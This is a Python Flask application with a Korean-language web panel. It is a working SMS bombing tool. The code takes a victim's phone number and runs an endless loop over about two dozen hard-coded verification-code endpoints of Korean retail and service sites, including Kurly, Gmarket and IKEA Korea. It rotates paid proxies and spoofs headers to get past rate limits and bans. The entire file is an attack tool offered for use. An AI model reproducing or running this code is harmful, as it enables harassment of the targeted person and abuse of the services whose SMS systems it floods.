from flask import Flask, request, jsonify, render_template_string
import asyncio
import aiohttp
import random
import re
import os
import threading
from urllib.parse import urlencode

app = Flask(__name__)

GLOBAL_STATE = {
    "running": False,
    "loop": None,
    "task": None,
    "sent": 0,
    "fail": 0,
    "logs": []
}

HTML = """
<!DOCTYPE html>
<html lang="ko">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>SMS Control - 24/7</title>
<style>
@import url('https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500;600;700;800&display=swap');
:root{
  --bg:#050203; --bg2:#0a0406; --panel:#0f0608; --panel2:#160a0e;
  --border:#2a0a12; --border2:#3d0f1a; --text:#f5e6ea; --muted:#a86b78; --dim:#6b3540;
  --red:#ff1f3d; --red2:#e11d48; --red3:#b91c1c; --rose:#fb7185;
  --green:#22c55e; --amber:#f59e0b;
}
*{box-sizing:border-box;margin:0;padding:0}
html,body{height:100%;overflow:hidden;}
body{
  font-family:'JetBrains Mono',monospace; color:var(--text); background:#050203;
  position:relative; display:flex; padding: 6px; border-radius: 14px;
}
body::before{
  content:''; position:absolute; inset:0; border-radius:14px; padding:3px;
  background:linear-gradient(135deg, #ff1f3d, #ff6b35, #b91c1c, #e11d48, #ff1f3d);
  background-size:300% 300%; animation:borderFlow 4s linear infinite;
  -webkit-mask:linear-gradient(#fff 0 0) content-box, linear-gradient(#fff 0 0);
  -webkit-mask-composite:xor; mask-composite:exclude; pointer-events:none; z-index:9998;
  filter:drop-shadow(0 0 8px rgba(255,31,61,.8)) drop-shadow(0 0 20px rgba(255,31,61,.4));
}
@keyframes borderFlow{0%{background-position:0% 50%}50%{background-position:100% 50%}100%{background-position:0% 50%}}
.app{
  flex:1; display:flex; flex-direction:column; background:var(--bg);
  border-radius:10px; overflow:hidden; position:relative; z-index:1;
}
.app::after{
  content:''; position:absolute; inset:0; pointer-events:none; z-index:9999;
  background:repeating-linear-gradient(0deg, rgba(255,31,61,.02) 0px, rgba(255,31,61,.02) 1px, transparent 1px, transparent 3px);
  mix-blend-mode:overlay; opacity:.5; border-radius:10px;
}
.app::before{
  content:''; position:absolute; inset:0; z-index:0;
  background:radial-gradient(circle at 20% 30%, rgba(220,38,38,.15), transparent 45%), radial-gradient(circle at 80% 70%, rgba(185,28,28,.12), transparent 50%), radial-gradient(circle at 50% 100%, rgba(255,31,61,.08), transparent 40%);
  background-size:200% 200%; animation:bgFlow 18s ease-in-out infinite; pointer-events:none;
}
@keyframes bgFlow{0%,100%{background-position:0% 50%}50%{background-position:100% 50%}}
.header{
  padding:11px 18px; background:rgba(10,4,6,.7); backdrop-filter:blur(14px);
  border-bottom:1px solid var(--border); display:flex; align-items:center; justify-content:space-between; flex-shrink:0; z-index:1;
}
.brand{display:flex; align-items:center; gap:10px}
.brand-icon{
  width:28px; height:28px; border-radius:7px; background:linear-gradient(135deg,var(--red3),var(--red));
  display:grid; place-items:center; font-size:12px; font-weight:800; color:#fff; box-shadow:0 0 20px rgba(255,31,61,.5);
}
.brand h1{font-size:13px; font-weight:700; letter-spacing:-.2px}
.brand span{font-size:10.5px; color:var(--muted); letter-spacing:.3px}
.header-right{display:flex; align-items:center; gap:10px}
.pill{
  display:flex; align-items:center; gap:6px; padding:5px 11px; border-radius:999px;
  background:var(--panel2); border:1px solid var(--border2); font-size:10.5px; font-weight:600; color:var(--muted); letter-spacing:.5px;
}
.dot{width:6px; height:6px; border-radius:50%; background:var(--dim); transition:all .3s;}
.dot.live{background:var(--red); box-shadow:0 0 10px rgba(255,31,61,1); animation:pulse 1.3s infinite;}
@keyframes pulse{0%,100%{opacity:1;transform:scale(1)}50%{opacity:.5;transform:scale(.8)}}
.main{flex:1; display:grid; grid-template-columns:330px 1fr; overflow:hidden; min-height:0; z-index:1;}
.sidebar{background:rgba(10,4,6,.6); backdrop-filter:blur(8px); border-right:1px solid var(--border); padding:14px 12px; overflow-y:auto; display:flex; flex-direction:column; gap:13px;}
.section-title{font-size:9.5px; font-weight:700; letter-spacing:1.8px; text-transform:uppercase; color:var(--red); margin-bottom:7px; display:flex; align-items:center; gap:7px; text-shadow:0 0 10px rgba(255,31,61,.6);}
.section-title::before{content:'>_'; font-size:9px; color:var(--red); animation:blink 1.2s infinite;}
@keyframes blink{0%,49%{opacity:1}50%,100%{opacity:.2}}
.section-title::after{content:''; flex:1; height:1px; background:linear-gradient(90deg,var(--border2),transparent);}
label.field{display:block; margin-bottom:9px}
label.field>span{display:block; font-size:10px; font-weight:500; color:var(--muted); margin-bottom:5px; letter-spacing:.3px;}
input[type=text],input[type=number],textarea{
  width:100%; background:rgba(15,6,8,.8); border:1px solid var(--border); color:var(--text); padding:8px 11px; border-radius:6px; font-size:12.5px; font-family:'JetBrains Mono',monospace; outline:none; transition:border-color .15s,box-shadow .15s;
}
input:focus,textarea:focus{border-color:var(--red2); box-shadow:0 0 0 3px rgba(225,29,72,.15),0 0 18px rgba(255,31,61,.12);}
textarea{height:95px; resize:vertical; font-size:10.5px; line-height:1.55}
.grid-2{display:grid; grid-template-columns:1fr 1fr; gap:9px}
.stats{display:grid; grid-template-columns:1fr 1fr 1fr; gap:7px; margin-top:auto;}
.stat{background:rgba(15,6,8,.8); border:1px solid var(--border); border-radius:8px; padding:9px 5px; text-align:center; position:relative; overflow:hidden;}
.stat::before{content:''; position:absolute; top:0; left:0; right:0; height:2px; background:currentColor; opacity:.65;}
.stat .num{font-size:18px; font-weight:700; letter-spacing:-.5px}
.stat .lbl{font-size:9px; color:var(--dim); margin-top:2px; text-transform:uppercase; letter-spacing:.9px;}
.stat.ok{color:var(--green)} .stat.err{color:var(--red)} .stat.tot{color:var(--rose)}
.btns{display:grid; grid-template-columns:1fr 1fr; gap:7px; padding-top:4px;}
button{border:none; border-radius:7px; padding:11px; font-size:12.5px; font-weight:700; font-family:'JetBrains Mono',monospace; cursor:pointer; transition:all .15s; letter-spacing:.5px; position:relative; overflow:hidden;}
button:active{transform:scale(.97)}
button:disabled{opacity:.35; cursor:not-allowed; transform:none}
.btn-start{background:linear-gradient(135deg,var(--red3),var(--red)); color:#fff; box-shadow:0 2px 14px rgba(255,31,61,.4);}
.btn-start:hover:not(:disabled){box-shadow:0 4px 26px rgba(255,31,61,.7); filter:brightness(1.1);}
.btn-stop{background:rgba(15,6,8,.8); color:var(--text); border:1px solid var(--border2);}
.btn-stop:hover:not(:disabled){background:#1c070b; border-color:var(--red); color:var(--red);}
.content{display:flex; flex-direction:column; overflow:hidden; background:rgba(5,2,3,.4);}
.log-bar{padding:8px 16px; border-bottom:1px solid var(--border); display:flex; justify-content:space-between; align-items:center; flex-shrink:0; background:rgba(10,4,6,.4);}
.log-bar span{font-size:10px; font-weight:700; letter-spacing:1.4px; text-transform:uppercase; color:var(--red); text-shadow:0 0 10px rgba(255,31,61,.6);}
.log-bar button{background:none; border:none; color:var(--dim); font-size:10.5px; font-weight:500; padding:4px 8px; border-radius:5px; cursor:pointer; font-family:'JetBrains Mono',monospace;}
.log-bar button:hover{color:var(--muted); background:var(--panel)}
.log{flex:1; overflow-y:auto; padding:12px 16px; font-size:11.5px; line-height:1.7; color:var(--muted); background:rgba(5,2,3,.35);}
.log .ok{color:var(--green); text-shadow:0 0 8px rgba(34,197,94,.4)}
.log .err{color:var(--red); text-shadow:0 0 8px rgba(255,31,61,.5)}
.log .info{color:#94a3b8} .log .warn{color:var(--amber)}
::-webkit-scrollbar{width:4px; height:4px}
::-webkit-scrollbar-track{background:transparent}
::-webkit-scrollbar-thumb{background:var(--border2); border-radius:2px}
::-webkit-scrollbar-thumb:hover{background:var(--red3)}
</style>
</head>
<body>
<div class="app">
  <div class="header">
    <div class="brand">
      <div class="brand-icon">S</div>
      <div>
        <h1>SMS Control 24/7</h1>
        <span>infinite loop panel</span>
      </div>
    </div>
    <div class="header-right">
      <div class="pill">
        <div class="dot" id="dot"></div>
        <span id="state-text">대기중</span>
      </div>
    </div>
  </div>

  <div class="main">
    <div class="sidebar">
      <div>
        <div class="section-title">Target</div>
        <label class="field"><span>전화번호</span>
          <input type="text" id="target" placeholder="01012345678">
        </label>
        <div class="grid-2">
          <label class="field"><span>딜레이 (ms)</span>
            <input type="number" id="delay" value="500" min="10">
          </label>
          <label class="field"><span>스레드</span>
            <input type="number" id="threads" value="100" min="1" max="200">
          </label>
        </div>
      </div>

      <div>
        <div class="section-title">Proxies</div>
        <label class="field" style="margin-bottom:0">
          <span>user:pass@ip:port</span>
          <textarea id="proxies" placeholder="유료 프록시를 여기에 붙여넣으세요"></textarea>
        </label>
      </div>

      <div class="stats">
        <div class="stat ok"><div class="num" id="sent">0</div><div class="lbl">성공</div></div>
        <div class="stat err"><div class="num" id="fail">0</div><div class="lbl">실패</div></div>
        <div class="stat tot"><div class="num" id="total">0</div><div class="lbl">합계</div></div>
      </div>

      <div class="btns">
        <button class="btn-start" id="btn-start">24시간 시작</button>
        <button class="btn-stop" id="btn-stop" disabled>중지</button>
      </div>
    </div>

    <div class="content">
      <div class="log-bar">
        <span>Live Log</span>
        <button id="clear-log">지우기</button>
      </div>
      <div class="log" id="log">
        대기 중 — 시작을 누르면 로그가 여기에 찍힌다
      </div>
    </div>
  </div>
</div>

<script>
let pollInterval = null;
let lastLogIndex = 0;
const logEl = document.getElementById('log');
const dot = document.getElementById('dot');
const stateText = document.getElementById('state-text');
const btnStart = document.getElementById('btn-start');
const btnStop = document.getElementById('btn-stop');

function appendLog(msg) {
    const line = document.createElement('div');
    if (msg.startsWith('[+]')) line.className = 'ok';
    else if (msg.startsWith('[-]')) line.className = 'err';
    else if (msg.startsWith('[*]')) line.className = 'info';
    else line.className = 'info';
    line.textContent = msg;
    logEl.appendChild(line);
    logEl.scrollTop = logEl.scrollHeight;
}

function setRunning(on) {
    dot.classList.toggle('live', on);
    stateText.textContent = on ? '24시간 가동중' : '대기중';
    btnStart.disabled = on;
    btnStop.disabled = !on;
}

async function startLoop() {
    const data = {
        phone: document.getElementById('target').value,
        proxies: document.getElementById('proxies').value,
        threads: document.getElementById('threads').value,
        delay: document.getElementById('delay').value
    };
    
    logEl.innerHTML = '';
    lastLogIndex = 0;
    appendLog('[*] 24시간 무한 루프 시작...');
    
    const res = await fetch('/api/start_loop', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify(data)
    });
    
    if (res.ok) {
        setRunning(true);
        if (pollInterval) clearInterval(pollInterval);
        pollInterval = setInterval(pollStatus, 1000);
    } else {
        appendLog('[-] 시작 실패 (프록시 확인)');
    }
}

async function pollStatus() {
    try {
        const res = await fetch(`/api/status?last=${lastLogIndex}`);
        const data = await res.json();
        
        document.getElementById('sent').textContent = data.sent;
        document.getElementById('fail').textContent = data.fail;
        document.getElementById('total').textContent = data.sent + data.fail;
        
        if (data.logs && data.logs.length > 0) {
            data.logs.forEach(msg => appendLog(msg));
            lastLogIndex += data.logs.length;
        }
        
        if (!data.running) {
            setRunning(false);
            clearInterval(pollInterval);
        }
    } catch(e) {}
}

btnStart.addEventListener('click', startLoop);

btnStop.addEventListener('click', async () => {
    await fetch('/api/stop_loop', {method: 'POST'});
    appendLog('[*] 중지 요청됨...');
});

document.getElementById('clear-log').addEventListener('click', () => {
    logEl.innerHTML = '';
});
</script>
</body>
</html>
"""

def split_phone(phone):
    clean = re.sub(r'[^0-9]', '', phone)
    return {
        "plain": clean, "dashed": f"{clean[:3]}-{clean[3:7]}-{clean[7:]}",
        "p1": clean[:3], "p2": clean[3:7], "p3": clean[7:]
    }

ENDPOINTS = [
    {"name": "mimi", "url": "https://www.miminemarket.com/Mypage/SendSmsTokenNum", "method": "POST", "type": "json", "payload": lambda p: {"sc_type": "6", "sc_htel1": p['p1'], "sc_htel2": p['p2'], "sc_htel3": p['p3']}, "success": lambda r, t: r == 200 and '"result":"ok"' in t},
    {"name": "noble", "url": "https://www.nnoble.co.kr/html/_include/send_sms.php", "method": "POST", "type": "form", "payload": lambda p: {"phone": p['dashed'], "type": "join"}, "success": lambda r, t: r == 200},
    {"name": "iamhere", "url": "https://www.iamhere.co.kr/member/hp_auth.asp", "method": "POST", "type": "form", "payload": lambda p: {"hp": p['plain'], "isTeacher": "1"}, "success": lambda r, t: r == 200},
    {"name": "oasis", "url": lambda p: f"https://www.oasis.co.kr/join/sendOtp/{p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200},
    {"name": "shopma", "url": "https://www.shopma.net/memjoin/epwsend.asp", "method": "POST", "type": "form", "payload": lambda p: {"phone": p['dashed'], "gub": "pe", "mobEm": "0", "cjumin1": "2011-01-01", "cname": ""}, "success": lambda r, t: r == 200},
    {"name": "motnany", "url": "https://asia-northeast3-motnanymarket.cloudfunctions.net/motnanyApi/auth/phone", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.motnany.com", "Referer": "https://www.motnany.com/"}},
    {"name": "farmerstore", "url": "https://www.farmerstore88.com/Mypage/SendSmsTokenNum", "method": "POST", "type": "json", "payload": lambda p: {"sc_type": "5", "sc_htel1": p['p1'], "sc_htel2": p['p2'], "sc_htel3": p['p3']}, "success": lambda r, t: r == 200 and '"result":"ok"' in t, "headers": {"Origin": "https://www.farmerstore88.com", "Referer": "https://www.farmerstore88.com/"}},
    {"name": "kurly", "url": "https://api.kurly.com/member/proxy/member-main/v1/member/sign-up/send/auth-code", "method": "POST", "type": "json", "payload": lambda p: {"mobileNumber": p['plain']}, "success": lambda r, t: r in (200, 204), "headers": {"Origin": "https://www.kurly.com"}},
    {"name": "encp", "url": "https://shop-api.e-ncp.com/authentications", "method": "POST", "type": "json", "payload": lambda p: {"notiAccount": p['plain'], "memberNo": None, "usage": "JOIN", "memberName": "", "type": "SMS"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.e-ncp.com", "Referer": "https://www.e-ncp.com/"}},
    {"name": "eyoumall", "url": lambda p: f"https://www.eyoumall.co.kr/shop/member/join_chk.php?type=hp_chk&sms_phone={p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200, "headers": {"Referer": "https://www.eyoumall.co.kr/", "Origin": "https://www.eyoumall.co.kr"}},
    {"name": "uglyus", "url": "https://api.uglyus.co.kr/users/send-validation", "method": "POST", "type": "json", "payload": lambda p: {"phone": p['plain']}, "success": lambda r, t: r in (200, 201), "headers": {"Origin": "https://uglyus.co.kr", "Referer": "https://uglyus.co.kr/"}},
    {"name": "8dogam", "url": "https://api.8dogam.com/web/verifications/sms", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.8dogam.com", "Referer": "https://www.8dogam.com/"}},
    {"name": "idus", "url": "https://www.idus.com/v2/api/aggregator/v1/user/cellphone/authentication", "method": "POST", "type": "json", "payload": lambda p: {"cellphone": p['dashed'], "from_seller": "0", "only_auth": "1", "platform": "web"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.idus.com", "Referer": "https://www.idus.com/"}},
    {"name": "snaps", "url": "https://kr-www-api.snaps.com/v1/account/user/join/certificate/sms", "method": "POST", "type": "json", "payload": lambda p: {"cellPhoneNumber": p['dashed']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.snaps.com", "Referer": "https://www.snaps.com/"}},
    {"name": "fruitsfamily", "url": "https://web-server.production.fruitsfamily.com/graphql", "method": "POST", "type": "json", "payload": lambda p: {"operationName": "requestIdentificationV2", "query": "query requestIdentificationV2($phone: String!) {\n requestIdentificationV2(phone: $phone)\n}", "variables": {"phone": p['plain']}}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.fruitsfamily.com", "Referer": "https://www.fruitsfamily.com/"}},
    {"name": "boribori", "url": "https://apix.boribori.co.kr/member/auth/nonMem", "method": "POST", "type": "json", "payload": lambda p: {"phone": p['dashed'], "siteCd": "2", "countryCd": "001", "langCd": "001", "deviceCd": "001", "mandM": "b_bori_pc_seo"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.boribori.co.kr", "Referer": "https://www.boribori.co.kr/"}},
    {"name": "giftishow", "url": lambda p: f"https://mobilecs.giftishow.co.kr/user/sendAuthNum?user_tel_num={p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200, "headers": {"Referer": "https://www.giftishow.co.kr/", "Origin": "https://www.giftishow.co.kr"}},
    {"name": "goobneshop", "url": "https://api.goobneshop.co.kr/api/public/phone/auth/member/send", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.goobneshop.co.kr", "Referer": "https://www.goobneshop.co.kr/"}},
    {"name": "ikea", "url": "https://kr.accounts.ikea.com/cim/kr/ko/v2/passwordless/start", "method": "POST", "type": "json", "payload": lambda p: {"flow": "PWDLESS_LOGIN_PHONE", "username": p['plain'], "consumer": "OWF", "phoneNumber": f"+82{p['plain'][1:]}"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.ikea.com", "Referer": "https://www.ikea.com/kr/ko/"}},
    {"name": "wingeat", "url": "https://api.wingeat.com/api/auth/sms/send", "method": "POST", "type": "json", "payload": lambda p: {"phone": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.wingeat.com", "Referer": "https://www.wingeat.com/"}},
    {"name": "wivismall", "url": "https://www.wivismall.com/customer/certno/send", "method": "POST", "type": "json", "payload": lambda p: {"cellPhnno": p['dashed'], "certnoSendGb": "JOIN", "certType": "MOBILE"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.wivismall.com", "Referer": "https://www.wivismall.com/"}},
    {"name": "posty", "url": "https://posty.kr/api/graphql/SendMobileAuthenticationToken", "method": "POST", "type": "json", "payload": lambda p: {"query": "mutation SendMobileAuthenticationToken($input: SendMobileAuthenticationTokenInput!) { sendMobileAuthenticationToken(input: $input) }", "variables": {"input": {"mobile_number": p['plain']}}}, "success": lambda r, t: r == 200 and "errors" not in t, "headers": {"Origin": "https://posty.kr", "Referer": "https://posty.kr/auth/authenticate-mobile"}},
    {"name": "lookpin", "url": "https://api.lookpin.co.kr/api/v3/sms-auth", "method": "POST", "type": "json", "payload": lambda p: {"phone_number": p['plain'], "app_hash": None, "country_code": None}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.lookpin.co.kr", "Referer": "https://www.lookpin.co.kr/", "lookpin-app-version": "2.18.18", "lookpin-platform": "Web-Renewal"}},
    {"name": "frip", "url": "https://identity.frip.co.kr/validation/phone/request", "method": "POST", "type": "json", "payload": lambda p: {"mobileNumber": p['plain']}, "success": lambda r, t: r in (200, 201), "headers": {"Origin": "https://www.frip.co.kr", "Referer": "https://www.frip.co.kr/"}},
    {"name": "cjonstyle", "url": "https://mapi.cjonstyle.com/api/member/join/sendSmsAuthNo", "method": "POST", "type": "json", "payload": lambda p: {"hpNo": p['plain']}, "success": lambda r, t: r == 200},
    {"name": "gmarket", "url": "https://member.gmarket.co.kr/member/join/smsAuthSend.do", "method": "POST", "type": "form", "payload": lambda p: {"hpNum": p['plain']}, "success": lambda r, t: r == 200}
]

async def worker_loop(phone, proxies, threads, delay):
    global GLOBAL_STATE
    p = split_phone(phone)
    sem = asyncio.Semaphore(int(threads))
    delay = int(delay) / 1000.0

    async def send_one(session):
        if not GLOBAL_STATE["running"]: return
        async with sem:
            if not GLOBAL_STATE["running"]: return
            proxy_raw = random.choice(proxies)
            proxy = f"http://{proxy_raw}"
            ep = random.choice(ENDPOINTS)
            
            try:
                headers = {
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
                    "Accept": "application/json, text/plain, */*"
                }
                if "headers" in ep: headers.update(ep["headers"])
                url = ep["url"](p) if callable(ep["url"]) else ep["url"]
                payload = ep["payload"](p)
                
                req_type = ep.get("type", "json")
                if req_type == "json":
                    headers["Content-Type"] = "application/json"
                    kwargs = {"json": payload}
                elif req_type == "form":
                    headers["Content-Type"] = "application/x-www-form-urlencoded"
                    kwargs = {"data": urlencode(payload)}
                else:
                    kwargs = {"params": payload}

                if ep["method"] == "GET":
                    async with session.get(url, headers=headers, proxy=proxy, timeout=3, **kwargs) as r:
                        status = r.status
                        text = (await r.read()).decode('utf-8', errors='ignore')
                else:
                    async with session.post(url, headers=headers, proxy=proxy, timeout=3, **kwargs) as r:
                        status = r.status
                        text = (await r.read()).decode('utf-8', errors='ignore')

                is_success = ep["success"](status, text)
                
                if is_success:
                    GLOBAL_STATE["sent"] += 1
                    GLOBAL_STATE["logs"].append(f"[+] {ep['name']} 성공 (문자 확인)")
                else:
                    GLOBAL_STATE["fail"] += 1
                    if status in (403, 429):
                        GLOBAL_STATE["logs"].append(f"[-] {ep['name']} 밴: {status}")
            except:
                GLOBAL_STATE["fail"] += 1
            
            if len(GLOBAL_STATE["logs"]) > 50:
                GLOBAL_STATE["logs"] = GLOBAL_STATE["logs"][-50:]
                
            await asyncio.sleep(delay)

    async with aiohttp.ClientSession() as session:
        tasks = []
        while GLOBAL_STATE["running"]:
            tasks = [t for t in tasks if not t.done()]
            while len(tasks) < int(threads) and GLOBAL_STATE["running"]:
                tasks.append(asyncio.create_task(send_one(session)))
            await asyncio.sleep(0.1)
        
        for t in tasks:
            t.cancel()

def run_async_loop(loop):
    asyncio.set_event_loop(loop)
    loop.run_forever()

@app.route('/')
def index(): return render_template_string(HTML)

@app.route('/api/start_loop', methods=['POST'])
def start_loop():
    global GLOBAL_STATE
    if GLOBAL_STATE["running"]:
        return jsonify({"error": "Already running"}), 400
    
    data = request.json
    proxies = [p.strip() for p in data.get('proxies', '').split('\n') if p.strip()]
    if not proxies:
        return jsonify({"error": "No proxies"}), 400
        
    if GLOBAL_STATE["loop"]:
        GLOBAL_STATE["loop"].call_soon_threadsafe(GLOBAL_STATE["loop"].stop)
    
    GLOBAL_STATE["running"] = True
    GLOBAL_STATE["sent"] = 0
    GLOBAL_STATE["fail"] = 0
    GLOBAL_STATE["logs"] = []
    
    new_loop = asyncio.new_event_loop()
    GLOBAL_STATE["loop"] = new_loop
    t = threading.Thread(target=run_async_loop, args=(new_loop,), daemon=True)
    t.start()
    
    GLOBAL_STATE["task"] = asyncio.run_coroutine_threadsafe(
        worker_loop(data['phone'], proxies, data['threads'], data['delay']), 
        new_loop
    )
    return jsonify({"status": "started"})

@app.route('/api/stop_loop', methods=['POST'])
def stop_loop():
    global GLOBAL_STATE
    GLOBAL_STATE["running"] = False
    if GLOBAL_STATE["loop"]:
        GLOBAL_STATE["loop"].call_soon_threadsafe(GLOBAL_STATE["loop"].stop)
        GLOBAL_STATE["loop"] = None
    return jsonify({"status": "stopped"})

@app.route('/api/status', methods=['GET'])
def get_status():
    global GLOBAL_STATE
    last = int(request.args.get('last', 0))
    logs = GLOBAL_STATE["logs"][last:]
    return jsonify({
        "running": GLOBAL_STATE["running"],
        "sent": GLOBAL_STATE["sent"],
        "fail": GLOBAL_STATE["fail"],
        "logs": logs
    })

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)
